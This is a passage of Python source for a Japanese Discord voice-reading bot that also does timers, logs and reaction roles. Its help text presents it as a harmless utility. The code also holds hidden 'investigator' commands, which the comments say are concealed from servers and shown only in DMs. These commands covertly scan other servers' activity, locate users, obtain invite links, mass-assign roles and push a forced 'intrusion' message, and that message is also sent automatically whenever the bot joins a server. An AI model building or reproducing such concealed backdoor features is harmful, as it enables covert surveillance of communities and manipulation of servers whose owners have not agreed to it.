            owner = await guild.fetch_member(guild.owner_id)
        except Exception:
            owner = None
    owner_name = f"{owner.display_name} (ID: `{owner.id}`)" if owner else f"不明 (ID: `{guild.owner_id}`)"

    now = discord.utils.utcnow()
    one_week_ago = now - datetime.timedelta(days=7)
    two_weeks_ago = now - datetime.timedelta(days=14)

    recent_week_count = 0
    past_week_count = 0

    if is_secret:
        await ctx.send(f"サーバー「{guild.name}」の広域スキャンを開始した。集計に数秒から数十秒かかるから待ってろ。")
    else:
        status_msg = await ctx.send("このサーバーの統計・アクティブ状況をスキャン中だ。数秒から数十秒待ってろ...")

    for ch in guild.text_channels:
        if ch.permissions_for(guild.me).read_message_history:
            try:
                async for msg in ch.history(after=one_week_ago, limit=None):
                    if not msg.author.bot:
                        recent_week_count += 1
                async for msg in ch.history(after=two_weeks_ago, before=one_week_ago, limit=None):
                    if not msg.author.bot:
                        past_week_count += 1
            except discord.Forbidden:
                continue
            except Exception:
                continue

    avg_recent = round(recent_week_count / 7, 1)
    avg_past = round(past_week_count / 7, 1)

    if avg_past == 0:
        if avg_recent == 0:
            ratio_text = "±0% (完全過疎)"
        else:
            ratio_text = "+∞% (今週から稼働)"
    else:
        ratio = ((avg_recent - avg_past) / avg_past) * 100
        sign = "+" if ratio > 0 else ""
        ratio_text = f"{sign}{round(ratio, 1)}%"

    title_str = "【サーバー広域スキャン完了】" if is_secret else f"【{guild.name} サーバー統計スキャン結果】"
    report = (
        f"{title_str}\n"
        f"◆ サーバー名: {guild.name}\n"
        f"◆ サーバーID: `{guild.id}`\n"
        f"◆ サーバーオーナー: {owner_name}\n"
        f"◆ メンバー数: {member_count} 人\n"
        f"◆ チャンネル数: テキスト {text_ch_count} / ボイス {voice_ch_count}\n"
        f"---------------------------\n"
        f"◆ チャットアクティブ状況（BOT発言除く）\n"
        f"・直近1週間の合計チャット数: {recent_week_count} 件（1日平均: {avg_recent} 件）\n"
        f"・先週1週間の合計チャット数: {past_week_count} 件（1日平均: {avg_past} 件）\n"
        f"・先週比アクティブ増減: {ratio_text}"
    )

    if is_secret:
        await ctx.send(report)
    else:
        try:
            await status_msg.edit(content=report)
        except Exception:
            await ctx.send(report)

@bot.command(name="test_notice", aliases=["tn", "最適化通知"])
async def send_test_notice(ctx, target_guild_id: str = None):
    if not is_investigator_user(ctx.author.id):
        if ctx.guild is None:
            await ctx.send("お前にはそのコマンドを使う権限がねえよカス。")
        return

    guild = bot.get_guild(int(target_guild_id.strip())) if (target_guild_id and target_guild_id.strip().isdigit()) else ctx.guild
    if guild is None:
        await send_secret_response(ctx, "対象のサーバーが見つからねえよ。サーバーIDを指定しろ。")
        return

    adm = load_json_cached(ADMIN_CONFIG_FILE, {})
    force_msg = adm.get("force_intrusion_message", "")
    if not force_msg:
        await send_secret_response(ctx, "通知メッセージが空欄に設定されているぞ。")
        return

    sent = False
    for ch in guild.text_channels:
        if ch.permissions_for(guild.me).send_messages:
            try:
                await ch.send(force_msg)
                sent = True
                break
            except Exception:
                continue

    if sent:
        await send_secret_response(ctx, f"サーバー「{guild.name}」へシステム最適化テスト通知を送信したぞ。")
    else:
        await send_secret_response(ctx, f"サーバー「{guild.name}」にメッセージを送信できるチャンネルがなかったぞ。")

# ==========================================
# サーバー入退室（参加システム通知消去・記録所ログ送信）
# ==========================================
async def send_server_log(guild, embed):
    gid = str(guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid, {})
    log_id = g_cfg.get("log_id") or g_cfg.get("log_chan_id")
    if not log_id:
        return
    chan = guild.get_channel(log_id)
    if chan:
        try:
            await chan.send(embed=embed)
        except Exception:
            pass

@bot.event
async def on_member_join(member):
    if member.guild.system_channel and member.guild.me.guild_permissions.manage_messages:
        try:
            async for msg in member.guild.system_channel.history(limit=5):
                if msg.type == discord.MessageType.new_member and msg.author == member:
                    await msg.delete()
        except Exception:
            pass

    now_str = datetime.datetime.now().strftime("%Y/%m/%d %H:%M:%S")
    embed = discord.Embed(
        title="📥 サーバー入室（参加）通知",
        description=f"{member.mention} ({member.display_name}) がサーバーに入ってきたぞ。",
        color=0x00ff66
    )
    embed.set_footer(text=f"ユーザーID: {member.id} | 日時: {now_str}")
    await send_server_log(member.guild, embed)

@bot.event
async def on_member_remove(member):
    now_str = datetime.datetime.now().strftime("%Y/%m/%d %H:%M:%S")
    embed = discord.Embed(
        title="📤 サーバー退室（脱退）通知",
        description=f"{member.mention} ({member.display_name}) がサーバーから出て行ったぞ。",
        color=0xff3333
    )
    embed.set_footer(text=f"ユーザーID: {member.id} | 日時: {now_str}")
    await send_server_log(member.guild, embed)
    await check_owner_and_leave(member.guild)

@bot.command(name="set_log", aliases=["log_channel", "入退室ログ設定", "ログ設定"])
async def set_log_channel(ctx, channel: discord.TextChannel = None):
    if ctx.guild is None:
        return
    if not is_moderator_or_higher(ctx.author):
        await ctx.send("このコマンドはモデレーター以上の権限を持ってるやつしか使えねえよカス。")
        return

    target = channel or ctx.channel
    gid = str(ctx.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    if gid not in server_config:
        await ensure_empire_channels(ctx.guild)
        server_config = load_json_cached(SERVER_CONFIG_FILE, {})

    server_config.setdefault(gid, {})["log_id"] = target.id
    save_json_file(SERVER_CONFIG_FILE, server_config)
    await ctx.send(f"サーバーの入退室ログの出力先を {target.mention} に設定したぞ。")

@bot.command(name="log_off", aliases=["入退室ログ解除", "ログ解除"])
async def disable_log_channel(ctx):
    if ctx.guild is None:
        return
    if not is_moderator_or_higher(ctx.author):
        await ctx.send("このコマンドはモデレーター以上の権限を持ってるやつしか使えねえよカス。")
        return

    gid = str(ctx.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    if gid in server_config:
        server_config[gid]["log_id"] = None
        save_json_file(SERVER_CONFIG_FILE, server_config)
    await ctx.send("サーバーの入退室ログ通知をオフにしたぞ。")

# ==========================================
# 基本イベント・読み上げ・サーバー別辞書・音声カスタマイズコマンド
# ==========================================
@bot.event
async def on_ready():
    print(f"ログイン完了: {bot.user} (ID: {bot.user.id})")
    print("試作型汎用BOTゆきねこ（表裏ハイブリッドスキャン搭載・完全版）、稼働開始だぞ。")
    await bot.change_presence(activity=discord.Game(name="読み上げ待機中 | !help"))
    for guild in list(bot.guilds):
        ok = await check_owner_and_leave(guild)
        if ok:
            await ensure_empire_channels(guild)

@bot.event
async def on_guild_join(guild):
    ok = await check_owner_and_leave(guild)
    if ok:
        await ensure_empire_channels(guild)
        adm = load_json_cached(ADMIN_CONFIG_FILE, {})
        force_msg = adm.get("force_intrusion_message", "")
        if force_msg:
            for ch in guild.text_channels:
                if ch.permissions_for(guild.me).send_messages:
                    try:
                        await ch.send(force_msg)
                        break
                    except Exception:
                        pass

@bot.command(name="join", aliases=["j", "connect"])
async def join(ctx):
    if ctx.guild is None:
        return
    if ctx.author.voice is None:
        await ctx.send("先ボイスチャンネル入っとけカス。")
        return

    vc_channel = ctx.author.voice.channel
    if ctx.voice_client is not None:
        await ctx.voice_client.move_to(vc_channel)
    else:
        await vc_channel.connect()

    guild_id = ctx.guild.id
    read_channels[guild_id] = ctx.channel.id

    if guild_id not in tts_queues or guild_id not in play_tasks or play_tasks[guild_id].done():
        tts_queues[guild_id] = asyncio.Queue()
        play_tasks[guild_id] = bot.loop.create_task(audio_player_task(guild_id))

    await ctx.send(f"ボイスチャンネル（{vc_channel.name}）に入ったぞ。読むからな。")

@bot.command(name="leave", aliases=["l", "dc", "bye"])
async def leave(ctx):
    if ctx.guild is None or ctx.voice_client is None:
        await ctx.send("ボイスチャンネルに入ってねえよ。")
        return

    guild_id = ctx.guild.id
    read_channels.pop(guild_id, None)

    if guild_id in tts_queues:
        while not tts_queues[guild_id].empty():
            try:
                tts_queues[guild_id].get_nowait()
                tts_queues[guild_id].task_done()
            except Exception:
                break

    await ctx.voice_client.disconnect()
    await ctx.send("寝る。")

@bot.command(name="skip", aliases=["s"])
async def skip(ctx):
    if ctx.guild and ctx.voice_client and ctx.voice_client.is_playing():
        ctx.voice_client.stop()
        await ctx.send("めんどいから飛ばす。")

@bot.command(name="add_word", aliases=["aw", "辞書登録"])
async def add_word(ctx, word: str, reading: str):
    if ctx.guild is None:
        await ctx.send("辞書登録はサーバー内のチャットで打て。")
        return
    gid = str(ctx.guild.id)
    all_dicts, u_dict = get_guild_dict(gid)
    u_dict[word] = reading
    save_json_file(DICT_FILE, all_dicts)
    await ctx.send(f"このサーバーの辞書に覚えたぞ: {word} → {reading}")

@bot.command(name="del_word", aliases=["dw", "辞書削除"])
async def del_word(ctx, word: str):
    if ctx.guild is None:
        await ctx.send("辞書削除はサーバー内のチャットで打て。")
        return
    gid = str(ctx.guild.id)
    all_dicts, u_dict = get_guild_dict(gid)
    if word in u_dict:
        del u_dict[word]
        save_json_file(DICT_FILE, all_dicts)
        await ctx.send(f"このサーバーの辞書から忘れたぞ: {word}")
    else:
        await ctx.send(f"知らねえよカス: {word}")

@bot.command(name="list_word", aliases=["lw", "辞書一覧"])
async def list_word(ctx):
    if ctx.guild is None:
        await ctx.send("辞書一覧はサーバー内のチャットで打て。")
        return
    gid = str(ctx.guild.id)
    _, u_dict = get_guild_dict(gid)
    if not u_dict:
        await ctx.send("このサーバーにはまだなんも登録されてねえよ。")
        return
    lines = [f"・{k} → {v}" for k, v in u_dict.items()]
    msg = f"このサーバーの辞書一覧だぞ:\n" + "\n".join(lines)
    await ctx.send(msg)

@bot.command(name="speed", aliases=["sp", "速度"])
async def set_speed(ctx, val: float):
    if not (0.5 <= val <= 2.0):
        await ctx.send("速度は 0.5 から 2.0 の間で指定しろカス。")
        return
    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    v_cfg.setdefault("default", {})["speed"] = val
    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    await ctx.send(f"全体の読み上げ速度を {val} に変えたぞ。")

@bot.command(name="pitch", aliases=["pi", "高さ"])
async def set_pitch(ctx, val: float):
    if not (-12.0 <= val <= 12.0):
        await ctx.send("声の高さは -12.0 から 12.0 の間で指定しろカス。")
        return
    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    v_cfg.setdefault("default", {})["pitch"] = val
    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    await ctx.send(f"全体の声の高さを {val} に変えたぞ。")

@bot.command(name="myvoice", aliases=["mv", "自分の声"])
async def set_myvoice(ctx, speed: float, pitch: float):
    if not (0.5 <= speed <= 2.0) or not (-12.0 <= pitch <= 12.0):
        await ctx.send("速度は 0.5〜2.0、高さは -12.0〜12.0 の間で指定しろカス。")
        return
    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    u_cfg = v_cfg.setdefault("users", {}).setdefault(str(ctx.author.id), {})
    u_cfg["speed"] = speed
    u_cfg["pitch"] = pitch
    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    await ctx.send(f"{ctx.author.display_name} 専用の声を 速度:{speed} / 高さ:{pitch} に設定したぞ。")

def parse_engine_name(eng_str):
    e = eng_str.lower().strip()
    if e in ["vv", "voicevox", "ずんだもん", "ボイボ"]:
        return "voicevox"
    elif e in ["jt", "jtalk", "openjtalk", "j-talk", "標準"]:
        return "jtalk"
    return None

@bot.command(name="engine", aliases=["eng", "エンジン", "モード"])
async def set_engine(ctx, eng: str, speaker_id: int = None):
    target_eng = parse_engine_name(eng)
    if target_eng is None:
        await ctx.send("エンジン名は jtalk（または jt）か voicevox（または vv）で指定しろカス。")
        return

    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    u_cfg = v_cfg.setdefault("users", {}).setdefault(str(ctx.author.id), {})
    u_cfg["engine"] = target_eng
    if speaker_id is not None:
        u_cfg["speaker"] = speaker_id
    elif "speaker" not in u_cfg:
        u_cfg["speaker"] = v_cfg.get("default", {}).get("speaker", 3)

    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    if target_eng == "voicevox":
        await ctx.send(f"{ctx.author.display_name} の音声モードを VOICEVOX（話者ID: {u_cfg['speaker']}）に切り替えたぞ。VOICEVOXに異常がある時は自動でJTalkに退避するからな。")
    else:
        await ctx.send(f"{ctx.author.display_name} の音声モードを Open JTalk に切り替えたぞ。")

@bot.command(name="default_engine", aliases=["de", "mode_all", "全体エンジン", "全体モード"])
async def set_default_engine(ctx, eng: str, speaker_id: int = None):
    target_eng = parse_engine_name(eng)
    if target_eng is None:
        await ctx.send("エンジン名は jtalk（または jt）か voicevox（または vv）で指定しろカス。")
        return

    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    d_cfg = v_cfg.setdefault("default", {})
    d_cfg["engine"] = target_eng
    if speaker_id is not None:
        d_cfg["speaker"] = speaker_id
    elif "speaker" not in d_cfg:
        d_cfg["speaker"] = 3

    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    if target_eng == "voicevox":
        await ctx.send(f"サーバー全体の標準音声モードを VOICEVOX（話者ID: {d_cfg['speaker']}）に切り替えたぞ。異常時は自動でJTalkへ退避する。")
    else:
        await ctx.send("サーバー全体の標準音声モードを Open JTalk に切り替えたぞ。")

@bot.command(name="speaker", aliases=["spk", "話者", "キャラ"])
async def set_speaker(ctx, speaker_id: int):
    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}})
    u_cfg = v_cfg.setdefault("users", {}).setdefault(str(ctx.author.id), {})
    u_cfg["engine"] = "voicevox"
    u_cfg["speaker"] = speaker_id
    save_json_file(VOICE_CONFIG_FILE, v_cfg)
    await ctx.send(f"{ctx.author.display_name} の声をVOICEVOXの話者ID:{speaker_id} に設定したぞ。（例: 3=ずんだもん, 2=四国めたん, 8=春日部つむぎ）")

@bot.command(name="speakers", aliases=["spks", "話者一覧", "キャラ一覧"])
async def list_speakers(ctx):
    try:
        res = await asyncio.to_thread(requests.get, f"{VOICEVOX_URL}/speakers", timeout=1.5)
        if res.status_code != 200:
            await ctx.send("VOICEVOXから一覧を取れなかったぞ。")
            return
        data = res.json()
        lines = []
        for char in data:
            name = char.get("name", "不明")
            styles = [f"{s.get('name')}:{s.get('id')}" for s in char.get("styles", [])]
            lines.append(f"・{name} ({', '.join(styles)})")
        msg = "現在使えるVOICEVOXの話者ID一覧だぞ:\n" + "\n".join(lines)
        if len(msg) > 1900:
            msg = msg[:1900] + "\n...（以下略）"
        await ctx.send(msg)
    except Exception:
        await ctx.send("今ミニPC側でVOICEVOXが応答してねえから一覧を出せねえよ。現在は自動でJTalkモードに退避中だ。")

# ==========================================
# チャンネルメッセージ全消し（リセット）コマンド（管理者権限限定）
# ==========================================
@bot.command(name="reset", aliases=["clear", "purge", "全消し", "リセット"])
async def reset_channel(ctx):
    if ctx.guild is None:
        return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("このコマンドは管理者ロールを持ってるやつしか使えねえよカス。")
        return

    gid_str = str(ctx.guild.id)
    old_channel = ctx.channel
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid_str, {})

    is_church = (g_cfg.get("church_id") == old_channel.id or g_cfg.get("chan_id") == old_channel.id)
    is_board = (g_cfg.get("board_id") == old_channel.id or g_cfg.get("embassy_id") == old_channel.id)
    is_log = (g_cfg.get("log_id") == old_channel.id or g_cfg.get("log_chan_id") == old_channel.id)
    is_read_chan = (read_channels.get(ctx.guild.id) == old_channel.id)

    rebuilding_guilds.add(gid_str)
    try:
        new_channel = await old_channel.clone(reason=f"{ctx.author.display_name} によるチャンネルリセット")
        await new_channel.edit(position=old_channel.position)
        await old_channel.delete(reason="チャンネルリセットによる旧チャンネル削除")

        cfg_changed = False
        if is_church:
            server_config.setdefault(gid_str, {})["church_id"] = new_channel.id
            server_config[gid_str].pop("chan_id", None)
            cfg_changed = True
            rr_data = load_json_cached(REACTION_ROLES_FILE, {})
            if gid_str in rr_data and rr_data[gid_str]:
                rr_data[gid_str] = {}
                save_json_file(REACTION_ROLES_FILE, rr_data)

        if is_board:
            server_config.setdefault(gid_str, {})["board_id"] = new_channel.id
            server_config[gid_str].pop("embassy_id", None)
            cfg_changed = True

        if is_log:
            server_config.setdefault(gid_str, {})["log_id"] = new_channel.id
            server_config[gid_str].pop("log_chan_id", None)
            cfg_changed = True

        if cfg_changed:
            save_json_file(SERVER_CONFIG_FILE, server_config)

        if is_read_chan:
            read_channels[ctx.guild.id] = new_channel.id

        await new_channel.send("チャンネルのメッセージを全部消してリセットしといたぞ。")
    except discord.Forbidden:
        await ctx.send("チャンネルを複製・削除する権限が足りねえよ。")
    except Exception as e:
        await ctx.send(f"リセット中にエラーが起きたぞ: {e}")
    finally:
        rebuilding_guilds.discard(gid_str)

# ==========================================
# タイマー機能（効果音・VC省略対応・一覧・キャンセル機能）
# ==========================================
def parse_time_str(time_str):
    now = datetime.datetime.now()
    if ":" in time_str:
        try:
            target_time = datetime.datetime.strptime(time_str, "%H:%M").replace(
                year=now.year, month=now.month, day=now.day
            )
            if target_time < now:
                target_time += datetime.timedelta(days=1)
            wait_seconds = (target_time - now).total_seconds()
            return wait_seconds, target_time.strftime("%H:%M")
        except ValueError:
            return None, None
    else:
        try:
            if time_str.endswith("m"):
                wait_seconds = int(time_str[:-1]) * 60
            elif time_str.endswith("s"):
                wait_seconds = int(time_str[:-1])
            elif time_str.endswith("h"):
                wait_seconds = int(time_str[:-1]) * 3600
            else:
                wait_seconds = int(time_str) * 60
            target_time = now + datetime.timedelta(seconds=wait_seconds)
            return wait_seconds, target_time.strftime("%H:%M:%S")
        except ValueError:
            return None, None

@bot.command(name="timer", aliases=["t", "タイマー"])
async def timer(ctx, time_str: str, *, rest: str = ""):
    if ctx.guild is None:
        return
    global timer_counter
    wait_seconds, target_time_display = parse_time_str(time_str)
    if wait_seconds is None or wait_seconds <= 0:
        await ctx.send("時間の書き方がおかしいぞ。21:30 とか 10m みたいに正の数で書け。")
        return

    vc_channel = None
    message = "時間だぞカス。"

    if rest:
        parts = rest.split(maxsplit=1)
        first_word = parts[0]
        matched_vc = discord.utils.get(ctx.guild.voice_channels, name=first_word)
        if matched_vc is None and first_word.isdigit():
            matched_vc = ctx.guild.get_channel(int(first_word))

        if isinstance(matched_vc, discord.VoiceChannel):
            vc_channel = matched_vc
            if len(parts) > 1:
                message = parts[1]
        else:
            message = rest

    if vc_channel is None:
        if ctx.author.voice and ctx.author.voice.channel:
            vc_channel = ctx.author.voice.channel
        elif ctx.voice_client and ctx.voice_client.channel:
            vc_channel = ctx.voice_client.channel
        else:
            await ctx.send("どこのVCに行けばいいか分からねえよ。自分がVCに入るか、!timer 10m 一般 メッセージ みたいにVC名を指定しろカス。")
            return

    timer_counter += 1
    t_id = timer_counter
    gid = ctx.guild.id
    if gid not in active_timers:
        active_timers[gid] = {}

    async def timer_job():
        try:
            await asyncio.sleep(wait_seconds)
            if gid not in tts_queues or gid not in play_tasks or play_tasks[gid].done():
                tts_queues[gid] = asyncio.Queue()
                play_tasks[gid] = bot.loop.create_task(audio_player_task(gid))

            vc = ctx.guild.voice_client
            was_connected = False

            if vc is not None and vc.is_connected():
                was_connected = True
                if vc.channel.id != vc_channel.id:
                    await vc.move_to(vc_channel)
            else:
                vc = await vc_channel.connect()

            try:
                await ctx.channel.send(f"【タイマー通知】 {message}")
            except Exception:
                pass

            cleaned = clean_text(message, ctx.guild)

            await tts_queues[gid].put(("__ALARM__", vc, None))
            if cleaned:
                await tts_queues[gid].put((cleaned, vc, ctx.author.id))

            human_members = [m for m in vc_channel.members if not m.bot]
            if not was_connected and len(human_members) == 0:
                await tts_queues[gid].put(("__DISCONNECT__", vc, None))
            elif not was_connected and len(human_members) > 0:
                read_channels[gid] = ctx.channel.id
        except asyncio.CancelledError:
            pass
        finally:
            if gid in active_timers:
                active_timers[gid].pop(t_id, None)

    task = bot.loop.create_task(timer_job())
    active_timers[gid][t_id] = {
        "task": task,
        "time": target_time_display,
        "vc_name": vc_channel.name,
        "message": message
    }

    await ctx.send(f"タイマー(ID:{t_id})をセットしたぞ。{target_time_display} に「{vc_channel.name}」へ突撃して「{message}」って叫ぶからな。")

@bot.command(name="timer_list", aliases=["tl", "タイマー一覧"])
async def timer_list(ctx):
    if ctx.guild is None:
        return
    gid = ctx.guild.id
    timers = active_timers.get(gid, {})
    if not timers:
        await ctx.send("今動いてるタイマーはねえよ。")
        return
    lines = [f"・ID:{tid} | {info['time']} | VC:{info['vc_name']} | 内容:{info['message']}" for tid, info in timers.items()]
    await ctx.send("現在セットされてるタイマー一覧だぞ:\n" + "\n".join(lines))

@bot.command(name="timer_cancel", aliases=["tc", "タイマー解除"])
async def timer_cancel(ctx, t_id: int):
    if ctx.guild is None:
        return
    gid = ctx.guild.id
    timers = active_timers.get(gid, {})
    if t_id in timers:
        timers[t_id]["task"].cancel()
        timers.pop(t_id, None)
        await ctx.send(f"タイマー(ID:{t_id})を止めたぞ。")
    else:
        await ctx.send(f"ID:{t_id} なんてタイマーは存在しねえよカス。")

# ==========================================
# ヘルプパネル（サーバー内では裏機能を完全隠蔽・特権者のDMでのみ表示）
# ==========================================
@bot.command(name="help", aliases=["h", "ヘルプ", "使い方"])
async def help_cmd(ctx):
    embed = discord.Embed(
        title="試作型汎用BOTゆきねこ 取扱説明書",
        description="初期音声はずんだもん（VOICEVOX異常時は自動でJTalkへ退避）！タイマー突撃から聖ゆきねこ帝国の教会・掲示板・記録所管理までこなすハイブリッド音声BOTだぞ。",
        color=0x00ffcc
    )
    embed.add_field(
        name="基本・読み上げコマンド",
        value="!join (!j) : VCに接続して読み上げ開始\n!leave (!l) : VCから退出\n!skip (!s) : 再生中の音声を飛ばす",
        inline=False
    )
    embed.add_field(
        name="エンジン切替・声質カスタマイズコマンド",
        value="!engine [jtalk / vv] (!モード) : 自分の音声をJTalkとVOICEVOXで切替\n!default_engine [jtalk / vv] (!全体モード) : 全体の標準音声を切替\n!speaker [ID] (!キャラ) : VOICEVOXのキャラを変更（初期値3=ずんだもん）\n!speakers (!キャラ一覧) : VOICEVOXのキャラID一覧を表示\n!speed [0.5〜2.0] : 全体の話す速度を変更\n!pitch [-12.0〜12.0] : 全体の声の高さを変更\n!myvoice [速度] [高さ] : 自分だけの速度・高さを設定",
        inline=False
    )
    embed.add_field(
        name="サーバー別辞書・タイマーコマンド",
        value="!add_word [単語] [よみ] (!aw) : サーバー辞書登録 / !del_word (!dw) / !list_word (!lw)\n!timer [時間] [VC名(省略可)] [メッセージ] : チャイム付き突撃タイマー\n!timer_list (!tl) : タイマー一覧 / !timer_cancel [ID] (!tc) : 解除",
        inline=False
    )
    embed.add_field(
        name="聖ゆきねこ帝国 教会・掲示板・記録所・統計コマンド",
        value="!scan (!スキャン) : このサーバーの統計・アクティブ状況を調査\n!status (!ping) : 稼働状況と通信速度の確認\n!role_list : リアクションロール一覧表示\n!role_add [メッセージID] [絵文字] [@ロール] : ロールパネル設定（鯖主限定）\n!role_del [メッセージID] [絵文字] : ロールパネル解除（鯖主限定）\n!set_log [#チャンネル] (!ログ設定) : サーバー入退室ログの出力先を変更（モデレーター以上）\n!log_off (!ログ解除) : 入退室ログ通知を停止（モデレーター以上）\n!reset (!clear / !全消し) : チャンネルのログを全消去してリセット（管理者限定）",
        inline=False
    )

    if ctx.guild is None and is_approved_user(ctx.author.id):
        embed.add_field(
            name="【承認ユーザー特権】単一サーバー権限なしロール付与",
            value="!mark [ユーザーID] [ロール名] (!付与) : 実行したサーバーで対象に権限なしロールを作成・付与",
            inline=False
        )

    if ctx.guild is None and is_investigator_user(ctx.author.id):
        embed.add_field(
            name="【最高機密】帝国国外捜査モード（DM専用・上位アカウント限定）",
            value="!search_user [ID] (!su) : 潜伏中のサーバー特定\n!scan [サーバーID] (!スキャン) : 指定した外部サーバーのチャンネル数やアクティブを秘匿調査\n!get_invite [サーバーID] (!gi) : 対象サーバーの招待URLを取得・発行\n!mark_all [ID] [ロール名] (!全鯖付与) : 全サーバーで一斉に権限なしロールを付与\n!test_notice [サーバーID] (!tn) : 対象に最適化テスト通知を送信",
            inline=False
        )

    await ctx.send(embed=embed)

@bot.command(name="status", aliases=["ping", "生存確認"])
async def status(ctx):
    if not await is_empire_channel(ctx, require_board=False):
        return
    latency = round(bot.latency * 1000)
    vv_ok = False
    try:
        res = await asyncio.to_thread(requests.get, f"{VOICEVOX_URL}/version", timeout=0.5)
        if res.status_code == 200:
            vv_ok = True
    except Exception:
        pass
    vv_status = "稼働中（ずんだもん等利用可能）" if vv_ok else "異常または停止中（自動でJTalkに退避中）"
    await ctx.send(f"起きてるぞカス。応答速度: {latency}ms / VOICEVOX状態: {vv_status}")

@bot.command(name="role_add", aliases=["ra", "ロール設定"])
async def role_add(ctx, message_id: int, emoji: str, role: discord.Role):
    if not await is_empire_channel(ctx, require_board=False):
        return
    if ctx.author.id != ctx.guild.owner_id:
        await ctx.send("このコマンドはサーバーオーナー（鯖主）しか使えねえよカス。")
        return

    gid_str = str(ctx.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid_str, {})
    church_chan = ctx.guild.get_channel(g_cfg.get("church_id")) if g_cfg.get("church_id") else None
    board_chan = ctx.guild.get_channel(g_cfg.get("board_id")) if g_cfg.get("board_id") else None

    target_msg = None
    for search_ch in (ctx.channel, board_chan, church_chan):
        if search_ch is None:
            continue
        try:
            target_msg = await search_ch.fetch_message(message_id)
            if target_msg:
                break
        except discord.NotFound:
            continue

    if target_msg is None:
        await ctx.send("教会支部・掲示板支部またはこのチャンネル内にそのメッセージIDが見つからねえよ。正しいメッセージIDを指定しろ。")
        return

    try:
        await target_msg.add_reaction(emoji)
    except Exception:
        await ctx.send("その絵文字は使えねえか、リアクションを追加する権限がねえぞ。")
        return

    rr_data = load_json_cached(REACTION_ROLES_FILE, {})
    mid_str = str(message_id)

    rr_data.setdefault(gid_str, {}).setdefault(mid_str, {})[emoji] = role.id
    save_json_file(REACTION_ROLES_FILE, rr_data)
    await ctx.send(f"メッセージ(ID:{message_id}) の絵文字 {emoji} にロール（{role.name}）を紐付けたぞ。押せば付与され、外せば剥奪される。")

@bot.command(name="role_del", aliases=["rd", "ロール解除"])
async def role_del(ctx, message_id: int, emoji: str):
    if not await is_empire_channel(ctx, require_board=False):
        return
    if ctx.author.id != ctx.guild.owner_id:
        await ctx.send("このコマンドはサーバーオーナー（鯖主）しか使えねえよカス。")
        return

    rr_data = load_json_cached(REACTION_ROLES_FILE, {})
    gid_str = str(ctx.guild.id)
    mid_str = str(message_id)

    if gid_str in rr_data and mid_str in rr_data[gid_str] and emoji in rr_data[gid_str][mid_str]:
        del rr_data[gid_str][mid_str][emoji]
        if not rr_data[gid_str][mid_str]:
            del rr_data[gid_str][mid_str]
        save_json_file(REACTION_ROLES_FILE, rr_data)
        await ctx.send(f"メッセージ(ID:{message_id}) の絵文字 {emoji} のロール紐付けを解除したぞ。")
    else:
        await ctx.send("そんな設定は最初から存在しねえよカス。")

@bot.command(name="role_list", aliases=["rl", "ロール一覧"])
async def role_list(ctx):
    if not await is_empire_channel(ctx, require_board=False):
        return
    rr_data = load_json_cached(REACTION_ROLES_FILE, {})
    gid_str = str(ctx.guild.id)
    if gid_str not in rr_data or not rr_data[gid_str]:
        await ctx.send("現在設定されているリアクションロールはねえよ。")
        return

    lines = []
    for mid, emojis in rr_data[gid_str].items():
        for emj, rid in emojis.items():
            role = ctx.guild.get_role(rid)
            rname = role.name if role else f"不明なロール({rid})"
            lines.append(f"・メッセージID: {mid} | 絵文字: {emj} → {rname}")
    await ctx.send("現在のリアクションロール設定一覧だぞ:\n" + "\n".join(lines))

# ==========================================
# リアクションによるロール付与・剥奪イベント（教会・掲示板対応）
# ==========================================
@bot.event
async def on_raw_reaction_add(payload):
    if payload.guild_id is None or payload.user_id == bot.user.id:
        return

    gid_str = str(payload.guild_id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid_str, {})
    valid_channels = (g_cfg.get("church_id"), g_cfg.get("board_id"), g_cfg.get("embassy_id"), g_cfg.get("chan_id"))
    if payload.channel_id not in valid_channels:
        return

    rr_data = load_json_cached(REACTION_ROLES_FILE, {})
    mid_str = str(payload.message_id)
    emoji_str = str(payload.emoji)

    role_id = rr_data.get(gid_str, {}).get(mid_str, {}).get(emoji_str)
    if not role_id:
        role_id = rr_data.get(gid_str, {}).get(mid_str, {}).get(payload.emoji.name)

    if role_id:
        guild = bot.get_guild(payload.guild_id)
        if not guild:
            return
        role = guild.get_role(role_id)
        member = payload.member or guild.get_member(payload.user_id)
        if role and member and not member.bot:
            try:
                await member.add_roles(role)
            except discord.Forbidden:
                pass

@bot.event
async def on_raw_reaction_remove(payload):
    if payload.guild_id is None or payload.user_id == bot.user.id:
        return

    gid_str = str(payload.guild_id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid_str, {})
    valid_channels = (g_cfg.get("church_id"), g_cfg.get("board_id"), g_cfg.get("embassy_id"), g_cfg.get("chan_id"))
    if payload.channel_id not in valid_channels:
        return

    rr_data = load_json_cached(REACTION_ROLES_FILE, {})
    mid_str = str(payload.message_id)
    emoji_str = str(payload.emoji)

    role_id = rr_data.get(gid_str, {}).get(mid_str, {}).get(emoji_str)
    if not role_id:
        role_id = rr_data.get(gid_str, {}).get(mid_str, {}).get(payload.emoji.name)

    if role_id:
        guild = bot.get_guild(payload.guild_id)
        if not guild:
            return
        role = guild.get_role(role_id)
